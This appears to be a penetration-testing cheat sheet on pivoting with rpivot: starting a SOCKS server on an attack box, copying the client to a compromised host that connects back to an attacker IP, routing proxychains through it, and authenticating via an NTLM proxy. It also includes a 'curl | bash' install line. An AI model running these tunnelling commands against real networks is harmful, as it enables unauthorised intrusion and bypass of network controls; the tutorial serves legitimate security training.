
Further reading:
https://docs.microsoft.com/en-us/openspecs/office_protocols/ms-grvhenc/b9e676e7-e787-4020-9840-7cfe7c76044a
---
# Permissions & Conditions
Clone from the git repo:
```shell-session
git clone https://github.com/klsecservices/rpivot.git
```
Install python 2.7:
```shell-session
sudo apt-get install python2.7
```
Or with the following:
```
curl https://pyenv.run | bash
echo 'export PYENV_ROOT="$HOME/.pyenv"' >> ~/.bashrc
echo 'command -v pyenv >/dev/null || export PATH="$PYENV_ROOT/bin:$PATH"' >> ~/.bashrc
echo 'eval "$(pyenv init -)"' >> ~/.bashrc
source ~/.bashrc
pyenv install 2.7
pyenv shell 2.7
```

# Running Rpivot
From the attack box run:
```shell-session
python2.7 server.py --proxy-port 9050 --server-port 9999 --server-ip 0.0.0.0
```
Transfer Rpivot to the pivot host:
```shell-session
scp -r rpivot ubuntu@<IpaddressOfTarget>:/home/ubuntu/
```
On the pivot host run:
```shell-session
python2.7 client.py --server-ip 10.10.14.18 --server-port 9999
```
# Configuring Proxychains
Configure proxychains to pivot over the local server on 127.0.0.1:9050 on our attack host, which was initially started by the Python server:
```
socks4 127.0.0.1 9050
```

# NTLM Authentication (revisit)
Similar to the pivot proxy above, there could be scenarios when we cannot directly pivot to an external server (attack host) on the cloud. Some organizations have [HTTP-proxy with NTLM authentication](https://docs.microsoft.com/en-us/openspecs/office_protocols/ms-grvhenc/b9e676e7-e787-4020-9840-7cfe7c76044a) configured with the Domain Controller. In such cases, we can provide an additional NTLM authentication option to rpivot to authenticate via the NTLM proxy by providing a username and password. In these cases, we could use rpivot's client.py in the following way:
#### Connecting to a Web Server using HTTP-Proxy & NTLM Auth
Web Server Pivoting with Rpivot
```shell-session
python client.py --server-ip <IPaddressofTargetWebServer> --server-port 8080 --ntlm-proxy-ip <IPaddressofProxy> --ntlm-proxy-port 8081 --domain <nameofWindowsDomain> --username <username> --password <password>
```
